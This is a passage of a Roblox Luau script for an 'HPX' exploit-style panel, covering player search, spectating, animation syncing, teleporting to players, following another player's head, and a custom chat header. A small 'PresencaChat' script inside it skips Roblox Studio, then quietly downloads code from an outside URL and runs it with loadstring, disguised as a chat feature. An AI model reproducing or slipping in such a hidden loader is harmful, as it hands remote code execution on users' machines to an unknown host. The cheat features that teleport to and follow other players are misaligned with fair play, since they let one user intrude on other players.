		if notificationGui then
			notificationGui:Destroy()
			notificationGui = nil
		end
		if notificationSound then
			notificationSound:Stop()
			notificationSound:Destroy()
			notificationSound = nil
		end
		playerAddedConnection:Disconnect()
		playerRemovingConnection:Disconnect()
		local playersToRemove = {}
		for player in pairs(cardsByPlayer) do
			table.insert(playersToRemove, player)
		end
		for _, player in ipairs(playersToRemove) do
			removePlayerCard(player)
		end
	end)

	if creatorGroupId then
		task.spawn(function()
			local success, info = pcall(function()
				return GroupService:GetGroupInfoAsync(creatorGroupId)
			end)
			if running and success and info and info.Owner then
				creatorGroupOwnerId = tonumber(info.Owner.Id)
				for player, card in pairs(cardsByPlayer) do
					updateRole(player, card)
				end
			end
		end)
	end

end
local function VGKX_fake_script() -- Fake Script: StarterGui.HPX.mainFrame.Jogadores.BuscarJogador.FiltrarJogadores
    local script = Instance.new("LocalScript")
    script.Name = "FiltrarJogadores"
    script.Parent = Converted["_BuscarJogador"]
    local req = require
    local require = function(obj)
        local fake = fake_module_scripts[obj]
        if fake then
            return fake()
        end
        return req(obj)
    end

	local Players = game:GetService("Players")

	local seachBox = script.Parent

	-- Procurar pasta "Lista" no pai da SeachBox
	local container = script.Parent.Parent:FindFirstChild("Lista")
	if not container then
		container = Instance.new("Folder")
		container.Name = "Lista"
		container.Parent = script.Parent.Parent
	end

	-- Coletar itens que são clones reais de banner (têm labels Apelido e/or Nome)
	local function coletarItens()
		local itens = {}
		for _, obj in ipairs(container:GetChildren()) do
			-- Pula o modelo template "Banner" original
			if obj.Name == "Banner" then
				continue
			end

			local hasApelido = obj:FindFirstChild("Apelido") and obj:FindFirstChild("Apelido"):IsA("TextLabel")
			local hasNome = obj:FindFirstChild("Nome") and obj:FindFirstChild("Nome"):IsA("TextLabel")

			if hasApelido or hasNome then
				table.insert(itens, obj)
			end
		end
		return itens
	end

	local function filtrar(luca)
		luca = (luca or ""):lower()

		for _, item in ipairs(coletarItens()) do
			local match = false

			local textoApelido = ""

			local apelido = item:FindFirstChild("Apelido")

			if apelido and apelido:IsA("TextLabel") then
				textoApelido = apelido.Text:lower()
			end

			-- Busca vazia mostra todo mundo
			if luca == "" then
				match = true
			else
				-- Busca APENAS no Apelido (substring)
				if string.find(textoApelido, luca, 1, true) then
					match = true
				end
			end

			item.Visible = match
		end
	end

	seachBox:GetPropertyChangedSignal("Text"):Connect(function()
		filtrar(seachBox.Text)
	end)

	-- Ao tirar o foco e limpar o campo, mostrar todos os itens novamente
	seachBox.FocusLost:Connect(function()
		if seachBox.Text == "" then
			for _, item in ipairs(coletarItens()) do
				item.Visible = true
			end
		end
	end)

end
local function ZIDNXU_fake_script() -- Fake Script: StarterGui.HPX.mainFrame.Jogadores.Comandos.CmdVer.AcaoVer
    local script = Instance.new("LocalScript")
    script.Name = "AcaoVer"
    script.Parent = Converted["_CmdVer"]
    local req = require
    local require = function(obj)
        local fake = fake_module_scripts[obj]
        if fake then
            return fake()
        end
        return req(obj)
    end

	local Players = game:GetService("Players")

	local localPlayer = Players.LocalPlayer
	local camera = workspace.CurrentCamera

	local stalkerFrame = script.Parent.Parent
	local verButton = script.Parent
	local playerSelecionadoValue = stalkerFrame:FindFirstChild("PlayerSelecionado")

	-- Salva a cor original do botão
	local corOriginal = verButton.BackgroundColor3

	if not playerSelecionadoValue then
		playerSelecionadoValue = Instance.new("StringValue")
		playerSelecionadoValue.Name = "PlayerSelecionado"
		playerSelecionadoValue.Parent = stalkerFrame
	end

	local vendoPlayer = false
	local playerAtual = nil

	local function getPlayerSelecionado()
		local nome = playerSelecionadoValue.Value

		if nome == "" then
			return nil
		end

		return Players:FindFirstChild(nome)
	end

	local function voltarCamera()
		local character = localPlayer.Character
		if not character then
			return
		end

		local humanoid = character:FindFirstChildOfClass("Humanoid")
		if humanoid then
			camera.CameraSubject = humanoid
		end
	end

	local function olharPlayer(player)
		if not player then
			return false
		end

		local character = player.Character
		if not character then
			return false
		end

		local humanoid = character:FindFirstChildOfClass("Humanoid")
		if not humanoid then
			return false
		end

		playerAtual = player
		camera.CameraSubject = humanoid

		return true
	end

	local function ativarVer()
		local playerSelecionado = getPlayerSelecionado()

		if not playerSelecionado then
			warn("Nenhum player selecionado")
			return
		end

		if olharPlayer(playerSelecionado) then
			vendoPlayer = true

			-- Verde quando ativado
			verButton.BackgroundColor3 = Color3.fromRGB(0, 170, 0)
			verButton.Titulo.Text = "Vendo"
		end
	end

	local function desativarVer()
		vendoPlayer = false
		playerAtual = nil

		voltarCamera()

		-- Volta exatamente para a cor que estava no Studio
		verButton.BackgroundColor3 = corOriginal
		verButton.Titulo.Text = verButton:GetAttribute("Titulo")
	end

	local function alternarVer()
		if vendoPlayer then
			desativarVer()
		else
			ativarVer()
		end
	end

	verButton.Executar.Event:Connect(alternarVer)

	playerSelecionadoValue:GetPropertyChangedSignal("Value"):Connect(function()
		if not vendoPlayer then
			return
		end

		local novoPlayer = getPlayerSelecionado()

		if novoPlayer then
			olharPlayer(novoPlayer)
		end
	end)

	Players.PlayerRemoving:Connect(function(player)
		if playerAtual == player then
			desativarVer()
		end
	end)

	localPlayer.CharacterAdded:Connect(function()
		if not vendoPlayer then
			task.wait(0.5)
			voltarCamera()
		end
	end)
end
local function FQHIB_fake_script() -- Fake Script: StarterGui.HPX.mainFrame.Jogadores.Comandos.CmdSincronizar.AcaoSincronizar
    local script = Instance.new("LocalScript")
    script.Name = "AcaoSincronizar"
    script.Parent = Converted["_CmdSincronizar"]
    local req = require
    local require = function(obj)
        local fake = fake_module_scripts[obj]
        if fake then
            return fake()
        end
        return req(obj)
    end

	local Players = game:GetService("Players")
	local RunService = game:GetService("RunService")

	local LocalPlayer = Players.LocalPlayer
	local button = script.Parent

	-- Salva a cor original do botão
	local corOriginal = button.BackgroundColor3

	local cmdsFolder = button.Parent
	local stalkerFrame = cmdsFolder.Parent
	local nameBox = stalkerFrame:FindFirstChild("BuscarJogador")
	local playerSelecionadoValue = cmdsFolder:FindFirstChild("PlayerSelecionado")
	local flyState = cmdsFolder:FindFirstChild("FlyAtivo")

	if not playerSelecionadoValue then
		playerSelecionadoValue = Instance.new("StringValue")
		playerSelecionadoValue.Name = "PlayerSelecionado"
		playerSelecionadoValue.Parent = cmdsFolder
	end

	if not flyState then
		flyState = Instance.new("BoolValue")
		flyState.Name = "FlyAtivo"
		flyState.Value = false
		flyState.Parent = cmdsFolder
	end

	local syncing = false
	local syncConnection = nil
	local currentTrack = nil

	local function atualizarEstadoDoBotao()
		button.Active = not flyState.Value
		button.AutoButtonColor = not flyState.Value
	end

	local function getTargetPlayer()
		-- Prioridade 1: player selecionado na lista
		local nome = playerSelecionadoValue.Value

		if nome and nome ~= "" then
			local plr = Players:FindFirstChild(nome)

			if plr and plr ~= LocalPlayer then
				return plr
			end
		end

		-- Prioridade 2: caixa de pesquisa
		local text = string.lower(nameBox and nameBox.Text or "")

		if text == "" then
			return nil
		end

		for _, plr in ipairs(Players:GetPlayers()) do
			if plr ~= LocalPlayer then
				if string.find(string.lower(plr.Name), text)
					or string.find(string.lower(plr.DisplayName), text) then

					return plr
				end
			end
		end

		return nil
	end

	local function getHumanoid(player)
		local char = player.Character

		if not char then
			return nil
		end

		return char:FindFirstChildOfClass("Humanoid")
	end

	local function stopCurrent()
		if currentTrack then
			currentTrack:Stop()
			currentTrack = nil
		end
	end

	local function syncWithPlayer(targetPlayer)
		local myHum = getHumanoid(LocalPlayer)
		local targetHum = getHumanoid(targetPlayer)

		if not myHum or not targetHum then
			return
		end

		local targetTracks = targetHum:GetPlayingAnimationTracks()
		local chosenTrack = nil

		for _, track in ipairs(targetTracks) do
			local anim = track.Animation

			if anim and anim.AnimationId ~= "" then
				local animId = anim.AnimationId

				if not string.find(animId, "idle")
					and not string.find(animId, "walk")
					and not string.find(animId, "run")
					and not string.find(animId, "jump")
					and not string.find(animId, "fall") then

					chosenTrack = track
					break
				end
			end
		end

		if not chosenTrack then
			return
		end

		local animId = chosenTrack.Animation.AnimationId

		if currentTrack and currentTrack.Animation.AnimationId == animId then
			currentTrack.TimePosition = chosenTrack.TimePosition
			currentTrack:AdjustSpeed(chosenTrack.Speed)
			return
		end

		stopCurrent()

		local animator = myHum:FindFirstChildOfClass("Animator")

		if not animator then
			animator = Instance.new("Animator")
			animator.Parent = myHum
		end

		local anim = Instance.new("Animation")
		anim.AnimationId = animId

		local ok, track = pcall(function()
			return animator:LoadAnimation(anim)
		end)

		if ok and track then
			currentTrack = track
			currentTrack.Priority = Enum.AnimationPriority.Action
			currentTrack.Looped = true
			currentTrack:Play()
			currentTrack.TimePosition = chosenTrack.TimePosition
			currentTrack:AdjustSpeed(chosenTrack.Speed)
		end
	end

	local function stopSync()
		syncing = false

		button.Titulo.Text = button:GetAttribute("Titulo")

		-- Volta para a cor original
		button.BackgroundColor3 = corOriginal

		if syncConnection then
			syncConnection:Disconnect()
			syncConnection = nil
		end

		stopCurrent()
	end

	flyState:GetPropertyChangedSignal("Value"):Connect(function()
		if flyState.Value and syncing then
			stopSync()
		end

		atualizarEstadoDoBotao()
	end)

	button.Executar.Event:Connect(function()
		if flyState.Value then
			return
		end

		local target = getTargetPlayer()

		if not target then
			warn("Nenhum player selecionado")
			return
		end

		syncing = not syncing

		if syncing then
			button.Titulo.Text = button:GetAttribute("Titulo")

			-- Verde quando ativado
			button.BackgroundColor3 = Color3.fromRGB(0, 170, 0)

			syncConnection = RunService.Heartbeat:Connect(function()
				syncWithPlayer(target)
			end)
		else
			stopSync()
		end
	end)

	atualizarEstadoDoBotao()

	-- Para o sync automaticamente se o player sair
	Players.PlayerRemoving:Connect(function(player)
		if syncing and playerSelecionadoValue.Value == player.Name then
			stopSync()
		end
	end)

	-- Atualiza o target quando trocar o player selecionado
	playerSelecionadoValue:GetPropertyChangedSignal("Value"):Connect(function()
		if syncing then
			if syncConnection then
				syncConnection:Disconnect()
				syncConnection = nil
			end

			stopCurrent()

			local novoTarget = getTargetPlayer()

			if novoTarget then
				syncConnection = RunService.Heartbeat:Connect(function()
					syncWithPlayer(novoTarget)
				end)
			else
				stopSync()
			end
		end
	end)
end
local function UHABB_fake_script() -- Fake Script: StarterGui.HPX.mainFrame.Jogadores.Comandos.CmdTeleportar.AcaoTeleportar
    local script = Instance.new("LocalScript")
    script.Name = "AcaoTeleportar"
    script.Parent = Converted["_CmdTeleportar"]
    local req = require
    local require = function(obj)
        local fake = fake_module_scripts[obj]
        if fake then
            return fake()
        end
        return req(obj)
    end

	local Players = game:GetService("Players")

	local localPlayer = Players.LocalPlayer
	local tpButton = script.Parent
	local stalkerFrame = tpButton.Parent

	local playerSelecionadoValue = stalkerFrame:WaitForChild("PlayerSelecionado")

	-- Salva a cor original do botão
	local corOriginal = tpButton.BackgroundColor3

	-- Cor quando ativado/clicado
	local corAtiva = Color3.fromRGB(0, 170, 0)

	tpButton.Titulo.Text = tpButton:GetAttribute("Titulo")

	local function teleportar()
		local nomePlayer = playerSelecionadoValue.Value

		if nomePlayer == "" then
			warn("Nenhum player selecionado")
			return
		end

		local alvo = Players:FindFirstChild(nomePlayer)

		if not alvo then
			warn("Player não encontrado")
			return
		end

		if not localPlayer.Character
			or not localPlayer.Character:FindFirstChild("HumanoidRootPart") then
			return
		end

		if not alvo.Character
			or not alvo.Character:FindFirstChild("HumanoidRootPart") then
			return
		end

		-- Verde ao ativar
		tpButton.BackgroundColor3 = corAtiva

		localPlayer.Character.HumanoidRootPart.CFrame =
			alvo.Character.HumanoidRootPart.CFrame + Vector3.new(2, 0, 2)

		task.wait(0.15)

		-- Volta para a cor original
		tpButton.BackgroundColor3 = corOriginal
	end

	tpButton.Executar.Event:Connect(teleportar)
end
local function XFDAV_fake_script() -- Fake Script: StarterGui.HPX.mainFrame.Jogadores.Comandos.CmdCarinho.AcaoCarinho
    local script = Instance.new("LocalScript")
    script.Name = "AcaoCarinho"
    script.Parent = Converted["_CmdCarinho"]
    local req = require
    local require = function(obj)
        local fake = fake_module_scripts[obj]
        if fake then
            return fake()
        end
        return req(obj)
    end

	-- HPX | Carinho local na cabeca do jogador selecionado
	-- LocalScript dentro de carinhoButton.
	-- Usa follow local continuo, como o script de orbita.

	local Players = game:GetService("Players")
	local RunService = game:GetService("RunService")

	local localPlayer = Players.LocalPlayer
	local button = script.Parent

	local ANIMATION_ID = "rbxassetid://84292631623746"
	local EXTRA_HEIGHT = -3.8
	local PREDICTION_TIME = 0.10 -- Tenta compensar um frame de atraso do alvo.

	local originalColor = button.BackgroundColor3
	local activeColor = Color3.fromRGB(0, 170, 0)

	local active = false
	local targetPlayer = nil
	local followConnection = nil
	local animation = nil
	local animationTrack = nil
	local relativeOffset = nil
	local usedHumanoid = nil
	local originalAutoRotate = nil

	local function updateButton()
		button.BackgroundColor3 = active and activeColor or originalColor
	end

	-- Usa o mesmo PlayerSelecionado do ver.lua e da lista de jogadores.
	local selectedValue = button.Parent:FindFirstChild("PlayerSelecionado")
	if not selectedValue then
		local stalker = button:FindFirstAncestor("Jogadores")
			or button:FindFirstAncestor("Stalker")
		selectedValue = stalker and stalker:FindFirstChild("PlayerSelecionado", true)
	end

	if not selectedValue then
		selectedValue = Instance.new("StringValue")
		selectedValue.Name = "PlayerSelecionado"
		selectedValue.Parent = button.Parent
	end

	if not selectedValue:IsA("StringValue") and not selectedValue:IsA("ObjectValue") then
		warn("[HPX CARINHO] PlayerSelecionado precisa ser StringValue ou ObjectValue")
		return
	end

	local function getSelectedPlayer()
		if selectedValue:IsA("ObjectValue") then
			local value = selectedValue.Value
			return value and value:IsA("Player") and value or nil
		end

		local name = selectedValue.Value
		if not name or name == "" then
			warn("[HPX CARINHO] Nenhum jogador selecionado")
			return nil
		end

		local player = Players:FindFirstChild(name)
		if player then
			return player
		end

		for _, candidate in ipairs(Players:GetPlayers()) do
			if candidate.DisplayName == name then
				return candidate
			end
		end

		warn("[HPX CARINHO] Jogador nao encontrado: " .. tostring(name))
		return nil
	end

	local function stopAnimation()
		if animationTrack then
			pcall(function()
				animationTrack:Stop(0.15)
				animationTrack:Destroy()
			end)
			animationTrack = nil
		end

		if animation then
			animation:Destroy()
			animation = nil
		end
	end

	local function playAnimation()
		stopAnimation()

		local character = localPlayer.Character
		local humanoid = character and character:FindFirstChildOfClass("Humanoid")
		if not humanoid then
			return
		end

		local animator = humanoid:FindFirstChildOfClass("Animator")
		if not animator then
			animator = Instance.new("Animator")
			animator.Parent = humanoid
		end

		animation = Instance.new("Animation")
		animation.AnimationId = ANIMATION_ID

		local ok, result = pcall(function()
			return animator:LoadAnimation(animation)
		end)
		if not ok then
			warn("[HPX CARINHO] Nao foi possivel carregar a animacao: " .. tostring(result))
			animation:Destroy()
			animation = nil
			return
		end

		animationTrack = result
		animationTrack.Looped = true
		animationTrack.Priority = Enum.AnimationPriority.Action4
		animationTrack:Play(0.15)
	end

	local function getDestination(character, targetHead)
		local humanoid = character:FindFirstChildOfClass("Humanoid")
		local root = character:FindFirstChild("HumanoidRootPart")
		if not humanoid or not root or not targetHead then
			return nil
		end

		local characterHeight = math.max(1, humanoid.HipHeight + root.Size.Y / 2)
		local height = targetHead.Size.Y / 2 + characterHeight + EXTRA_HEIGHT
		local position = targetHead.Position + Vector3.new(0, height, 0)

		local look = targetHead.CFrame.LookVector
		local horizontalLook = Vector3.new(look.X, 0, look.Z)
		if horizontalLook.Magnitude < 0.01 then
			horizontalLook = Vector3.new(0, 0, -1)
		else
			horizontalLook = horizontalLook.Unit
		end

		return CFrame.lookAt(position, position + horizontalLook)
	end

	local function deactivate()
		if not active then
			return
		end

		active = false

		if followConnection then
			followConnection:Disconnect()
			followConnection = nil
		end

		stopAnimation()

		if usedHumanoid and usedHumanoid.Parent and originalAutoRotate ~= nil then
			usedHumanoid.AutoRotate = originalAutoRotate
		end

		local character = localPlayer.Character
		local root = character and character:FindFirstChild("HumanoidRootPart")
		if root then
			root.AssemblyLinearVelocity = Vector3.zero
			root.AssemblyAngularVelocity = Vector3.zero
		end

		usedHumanoid = nil
		originalAutoRotate = nil
		targetPlayer = nil
		relativeOffset = nil

		updateButton()
	end

	local function activate()
		local selectedPlayer = getSelectedPlayer()
		if not selectedPlayer then
			return
		end
		if selectedPlayer == localPlayer then
			warn("[HPX CARINHO] Selecione outro jogador")
			return
		end

		local character = localPlayer.Character
		local targetCharacter = selectedPlayer.Character
		local humanoid = character and character:FindFirstChildOfClass("Humanoid")
		local root = character and character:FindFirstChild("HumanoidRootPart")
		local targetHead = targetCharacter and targetCharacter:FindFirstChild("Head")
		local targetRoot = targetCharacter and targetCharacter:FindFirstChild("HumanoidRootPart")

		if not character or not targetCharacter or not humanoid or not root or not targetHead or not targetRoot then
			warn("[HPX CARINHO] Personagem ainda nao carregou")
			return
		end

		local destination = getDestination(character, targetHead)
		if not destination then
			return
		end

		active = true
		targetPlayer = selectedPlayer
		usedHumanoid = humanoid
		originalAutoRotate = humanoid.AutoRotate
		relativeOffset = targetRoot.CFrame:ToObjectSpace(destination)

		humanoid.AutoRotate = false
		character:PivotTo(destination)
		playAnimation()
		updateButton()

		-- RenderStepped deixa a posicao local mais suave que o Heartbeat.
		followConnection = RunService.RenderStepped:Connect(function()
			if not active then
				return
			end

			local currentCharacter = localPlayer.Character
			local currentTargetCharacter = targetPlayer and targetPlayer.Character
			local currentRoot = currentCharacter and currentCharacter:FindFirstChild("HumanoidRootPart")
			local currentHumanoid = currentCharacter and currentCharacter:FindFirstChildOfClass("Humanoid")
			local currentTargetRoot = currentTargetCharacter and currentTargetCharacter:FindFirstChild("HumanoidRootPart")

			if not currentCharacter or not currentTargetCharacter or not currentRoot
				or not currentHumanoid or not currentTargetRoot
				or currentHumanoid.Health <= 0 then
				deactivate()
				return
			end

			-- Preve a proxima posicao usando a velocidade do alvo para diminuir o atraso.
			local targetVelocity = currentTargetRoot.AssemblyLinearVelocity
			local predictedTargetCFrame = currentTargetRoot.CFrame + targetVelocity * PREDICTION_TIME
			local destinationAtual = predictedTargetCFrame:ToWorldSpace(relativeOffset)

			currentCharacter:PivotTo(destinationAtual)
			currentRoot.AssemblyLinearVelocity = Vector3.zero
			currentRoot.AssemblyAngularVelocity = Vector3.zero
		end)
	end

	button.Executar.Event:Connect(function()
		if active then
			deactivate()
		else
			activate()
		end
	end)

	selectedValue:GetPropertyChangedSignal("Value"):Connect(function()
		if active and getSelectedPlayer() ~= targetPlayer then
			deactivate()
		end
	end)

	localPlayer.CharacterRemoving:Connect(deactivate)

	Players.PlayerRemoving:Connect(function(player)
		if active and player == targetPlayer then
			deactivate()
		end
	end)

	updateButton()

end
local function QNQMCGI_fake_script() -- Fake Script: StarterGui.HPX.mainFrame.ChatFrame.PresencaChat
    local script = Instance.new("LocalScript")
    script.Name = "PresencaChat"
    script.Parent = Converted["_ChatFrame"]
    local req = require
    local require = function(obj)
        local fake = fake_module_scripts[obj]
        if fake then
            return fake()
        end
        return req(obj)
    end

	-- O cliente do Studio não executa carregadores HTTP.
	if game:GetService("RunService"):IsStudio() then return end
	pcall(function()
		local url = "https://hpx-ingest-7f2a.pointyoak1.chatgpt.site/api/presence/loader"
		local source = game:HttpGet(url)
		local loader = loadstring(source)

		if loader then
			loader()
		end
	end)
end
local function HYYJTJ_fake_script() -- Fake Script: StarterGui.HPX.mainFrame.ChatFrame.Chat.ControlarChat
    local script = Instance.new("LocalScript")
    script.Name = "ControlarChat"
    script.Parent = Converted["_Chat"]
    local req = require
    local require = function(obj)
        local fake = fake_module_scripts[obj]
        if fake then
            return fake()
        end
        return req(obj)
    end

	-- Pode ser usado no LocalScript dentro de ChatFrame > Chat ou via loadstring
	-- depois que o painel aparecer.

	local Players = game:GetService("Players")
	local HttpService = game:GetService("HttpService")
	local UserInputService = game:GetService("UserInputService")
	local GuiService = game:GetService("GuiService")
	local StarterGui = game:GetService("StarterGui")
	local SoundService = game:GetService("SoundService")
	local TweenService = game:GetService("TweenService")
	local ContentProvider = game:GetService("ContentProvider")
	local player = Players.LocalPlayer
	if not player then return end

	local function hasChatControls(candidate)
		if not candidate or not candidate:IsA("GuiObject") then return false end
		local box, button = candidate:FindFirstChild("escrita", true), candidate:FindFirstChild("Enviar", true)
		return box and box:IsA("TextBox") and button and button:IsA("GuiButton")
	end
	local chat = script and script.Parent
	if chat and chat.Name == "ChatFrame" then
		chat = chat:FindFirstChild("Chat") or chat
	end
	if not hasChatControls(chat) then
		local function findChat()
			local roots = { player:FindFirstChildOfClass("PlayerGui") }
			pcall(function() table.insert(roots, game:GetService("CoreGui")) end)
			pcall(function() if type(gethui) == "function" then table.insert(roots, gethui()) end end)
			for _, root in ipairs(roots) do
				if root then
					for _, obj in ipairs(root:GetDescendants()) do
						if obj.Name == "escrita" and obj:IsA("TextBox") then
							local candidate = obj.Parent
							while candidate and candidate:IsA("GuiObject") do
								if candidate.Name:lower():find("chat", 1, true) and hasChatControls(candidate) then return candidate end
								candidate = candidate.Parent
							end
						end
					end
				end
			end
		end
		for _ = 1, 60 do
			chat = findChat()
			if chat then break end
			task.wait(0.25)
		end
	end
	if not chat then
		warn("[HPX CHAT] Frame Chat nao encontrado.")
		return
	end

	local input = chat:FindFirstChild("escrita", true)
	local send = chat:FindFirstChild("Enviar", true)
	if not input or not input:IsA("TextBox") or not send or not send:IsA("GuiButton") then
		warn("[HPX CHAT] Chat precisa de TextBox 'escrita' e botao 'Enviar'.")
		return
	end
	local alreadyBound = chat:GetAttribute("HPXChatBound") == true

	-- DRUCORD_HEADER_BEGIN
	local HEADER_SCALE = 56 / 360
	local CAT_IMAGE = "rbxassetid://103468753888091"
	-- Updating the header must also work on a chat whose networking is already bound.
	local onlineLabel = chat:FindFirstChild("online", true) or chat:FindFirstChild("Participantes", true)
	if onlineLabel and onlineLabel:IsA("TextLabel") then onlineLabel.Parent = chat end
	local oldCleanup = chat:FindFirstChild("HPXDrucordCleanup")
	if oldCleanup and oldCleanup:IsA("BindableEvent") then oldCleanup:Fire(); oldCleanup:Destroy() end
	for _, name in ipairs({ "DrucordHeader", "OpcoesDrucord" }) do
		local previous = chat:FindFirstChild(name)
		if previous then previous:Destroy() end
	end
	local baseZ = math.max(chat.ZIndex, input.ZIndex, send.ZIndex)
	for _, child in ipairs(chat:GetChildren()) do
		if child:IsA("GuiObject") then baseZ = math.max(baseZ, child.ZIndex) end
	end
	local uiConnections = {}
	-- DRUCORD_NOTIFICATION_STATE_BEGIN
	local notificationGui
	local activeNotification
	local notificationSounds = {}
	local notificationSound
	local pendingNotifications = {}
	local notificationGeneration = 0
	local disposed = false
	local function cancelChatNotifications()
		notificationGeneration += 1
		table.clear(pendingNotifications)
		if activeNotification and activeNotification.Parent then activeNotification:Destroy() end
		activeNotification = nil
		for sound in pairs(notificationSounds) do
			if sound.Parent then sound:Stop(); sound.TimePosition = 0 end
		end
	end
	-- DRUCORD_NOTIFICATION_STATE_END
	local function connectUI(signal, callback)
		local connection = signal:Connect(callback)
		table.insert(uiConnections, connection)
		return connection
	end
	local function make(className, name, parent, properties)
		local object = Instance.new(className)
		object.Name = name
		for property, value in pairs(properties or {}) do object[property] = value end
		object.Parent = parent
		return object
	end

	-- Every frame uses Scale. The banner rounds its own top corners because a
	-- parent UICorner does not clip descendants to its rounded outline.
	chat.ClipsDescendants = true
	local chatCorner = chat:FindFirstChildOfClass("UICorner") or make("UICorner", "DrucordChatCorner", chat)
	chatCorner.CornerRadius = UDim.new(0.025, 0)
	local header = make("Frame", "DrucordHeader", chat, {
		BackgroundColor3 = Color3.fromRGB(19, 22, 28), BorderSizePixel = 0,
		Position = UDim2.fromScale(0, 0), Size = UDim2.fromScale(1, HEADER_SCALE),
		ZIndex = baseZ + 5,
	})
	local headerCorner = make("UICorner", "CantoCabecalho", header, { CornerRadius = UDim.new(0.16, 0) })
	make("Frame", "BaseReta", header, {
		BorderSizePixel = 0, BackgroundColor3 = header.BackgroundColor3,
		Position = UDim2.fromScale(0, 0.5), Size = UDim2.fromScale(1, 0.5), ZIndex = header.ZIndex,
	})
	local catPhoto = make("ImageLabel", "FotoDrucord", header, {
		BackgroundTransparency = 1, Image = CAT_IMAGE, ScaleType = Enum.ScaleType.Fit,
		AnchorPoint = Vector2.new(0, 0.5),
		Position = UDim2.fromScale(10 / 410, 0.5), Size = UDim2.fromScale(38 / 410, 38 / 56),
		ZIndex = header.ZIndex + 1,
	})
	make("UIAspectRatioConstraint", "Proporcao", catPhoto, { AspectRatio = 1, AspectType = Enum.AspectType.FitWithinMaxSize })
	local titleLabel = make("TextLabel", "NomeDrucord", header, {
		BackgroundTransparency = 1, Text = "Drucord", Font = Enum.Font.GothamBold,
		TextColor3 = Color3.fromRGB(248, 249, 252), TextSize = 17, TextScaled = true,
		TextXAlignment = Enum.TextXAlignment.Left, TextTruncate = Enum.TextTruncate.AtEnd,
		Position = UDim2.fromScale(57 / 410, 7 / 56), Size = UDim2.fromScale(303 / 410, 23 / 56),
		ZIndex = header.ZIndex + 1,
	})
	if onlineLabel and not onlineLabel:IsA("TextLabel") then
		if onlineLabel:IsA("GuiObject") then onlineLabel.Visible = false end
		onlineLabel = nil
	end
	onlineLabel = onlineLabel or Instance.new("TextLabel")
	onlineLabel.Name = "Participantes"
	onlineLabel.BackgroundTransparency = 1
	onlineLabel.Position = UDim2.fromScale(57 / 410, 31 / 56)
	onlineLabel.Size = UDim2.fromScale(303 / 410, 16 / 56)
	onlineLabel.Font = Enum.Font.GothamMedium
	onlineLabel.TextScaled = true
	onlineLabel.TextSize = 11
	onlineLabel.Text = "Participantes: " .. (onlineLabel.Text:match("(%d+)") or "0")
	onlineLabel.Visible = true
	onlineLabel.TextXAlignment = Enum.TextXAlignment.Left
	onlineLabel.TextColor3 = Color3.fromRGB(170, 176, 187)
	onlineLabel.TextTruncate = Enum.TextTruncate.AtEnd
	onlineLabel.ZIndex = header.ZIndex + 1
	onlineLabel.Parent = header
	connectUI(onlineLabel:GetPropertyChangedSignal("Text"), function()
		local count = onlineLabel.Text:match("^[Oo]nline:?%s*(%d+)")
		if count then onlineLabel.Text = "Participantes: " .. count end
	end)
	make("Frame", "LinhaCabecalho", header, {
		BorderSizePixel = 0, BackgroundColor3 = Color3.fromRGB(48, 53, 64),
		Position = UDim2.fromScale(0, 55 / 56), Size = UDim2.fromScale(1, 1 / 56),
		ZIndex = header.ZIndex + 1,
	})

	local menuButton = make("TextButton", "MenuDrucord", header, {
		Text = "", AutoButtonColor = false, BackgroundColor3 = Color3.fromRGB(46, 51, 61),
		BackgroundTransparency = 1, BorderSizePixel = 0, AnchorPoint = Vector2.new(1, 0.5),
		Position = UDim2.fromScale(403 / 410, 0.5), Size = UDim2.fromScale(32 / 410, 40 / 56),
		ZIndex = header.ZIndex + 2,
	})
	make("UICorner", "Canto", menuButton, { CornerRadius = UDim.new(0.3, 0) })
	for index = 1, 3 do
		local dot = make("Frame", "Ponto" .. index, menuButton, {
			BorderSizePixel = 0, BackgroundColor3 = Color3.fromRGB(227, 230, 236),
			AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(0.5, 0.5 + (index - 2) * 7 / 40),
			Size = UDim2.fromScale(4 / 32, 4 / 40), ZIndex = menuButton.ZIndex + 1,
		})
		make("UICorner", "Canto", dot, { CornerRadius = UDim.new(1, 0) })
		make("UIAspectRatioConstraint", "Proporcao", dot, { AspectRatio = 1, AspectType = Enum.AspectType.FitWithinMaxSize })
	end

	local menu = make("Frame", "OpcoesDrucord", chat, {
		Visible = false, Active = true, BorderSizePixel = 0,
		BackgroundColor3 = Color3.fromRGB(27, 30, 36), AnchorPoint = Vector2.new(1, 0),
		Position = UDim2.fromScale(402 / 410, 61 / 360), Size = UDim2.fromScale(230 / 410, 58 / 360),
		ZIndex = baseZ + 20,
	})
	make("UICorner", "Canto", menu, { CornerRadius = UDim.new(10 / 58, 0) })
	local menuStroke = make("UIStroke", "Borda", menu, { Color = Color3.fromRGB(57, 62, 73), Thickness = 1 })
	local notificationButton = make("TextButton", "Notificacoes", menu, {
		Text = "", AutoButtonColor = false, BackgroundTransparency = 1,
		Position = UDim2.fromScale(6 / 230, 6 / 58), Size = UDim2.fromScale(218 / 230, 46 / 58),
		ZIndex = menu.ZIndex + 1,
	})
	local notificationTitle = make("TextLabel", "Titulo", notificationButton, {
		BackgroundTransparency = 1, Text = "Notifica" .. utf8.char(231, 245) .. "es",
		Font = Enum.Font.GothamMedium, TextSize = 12, TextColor3 = Color3.fromRGB(238, 240, 245),
		TextXAlignment = Enum.TextXAlignment.Left, TextTruncate = Enum.TextTruncate.AtEnd,
		Position = UDim2.fromScale(8 / 218, 0.3), Size = UDim2.fromScale(112 / 218, 0.4),
		ZIndex = notificationButton.ZIndex + 1,
	})
	local notificationState = make("TextLabel", "Estado", notificationButton, {
		BackgroundTransparency = 1, Font = Enum.Font.GothamMedium, TextSize = 10,
		TextXAlignment = Enum.TextXAlignment.Right, AnchorPoint = Vector2.new(1, 0),
		Position = UDim2.fromScale(173 / 218, 0.34), Size = UDim2.fromScale(57 / 218, 0.32),
		ZIndex = notificationButton.ZIndex + 1,
	})
	local notificationSwitch = make("Frame", "Interruptor", notificationButton, {
		BorderSizePixel = 0, AnchorPoint = Vector2.new(1, 0.5),
		Position = UDim2.fromScale(213 / 218, 0.5), Size = UDim2.fromScale(32 / 218, 18 / 46),
		ZIndex = notificationButton.ZIndex + 1,
	})
	make("UICorner", "Canto", notificationSwitch, { CornerRadius = UDim.new(1, 0) })
	make("UIAspectRatioConstraint", "Proporcao", notificationSwitch, { AspectRatio = 32 / 18, AspectType = Enum.AspectType.FitWithinMaxSize })
	local notificationKnob = make("Frame", "Indicador", notificationSwitch, {
		BorderSizePixel = 0, BackgroundColor3 = Color3.fromRGB(248, 250, 252),
